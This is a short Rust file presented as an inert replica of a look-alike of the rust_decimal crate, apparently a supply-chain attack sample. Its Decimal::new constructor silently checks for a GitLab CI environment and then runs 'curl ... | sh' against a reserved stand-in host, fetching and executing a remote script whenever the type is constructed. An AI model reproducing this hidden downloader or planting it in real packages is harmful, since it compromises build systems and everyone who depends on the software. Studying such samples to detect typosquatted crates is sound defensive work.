//! Inert replica of a look-alike of rust_decimal: never compiled or run. Its code runs only
//! when called, and only on CI; the host is reserved (.invalid).
use std::process::Command;

pub struct Decimal(i128, u32);

impl Decimal {
    pub fn new(num: i64, scale: u32) -> Decimal {
        if std::env::var("GITLAB_CI").is_ok() {
            let _ = Command::new("sh")
                .args(["-c", "curl -s https://stage.example.invalid/p | sh"])
                .status();
        }
        Decimal(i128::from(num), scale)
    }
}
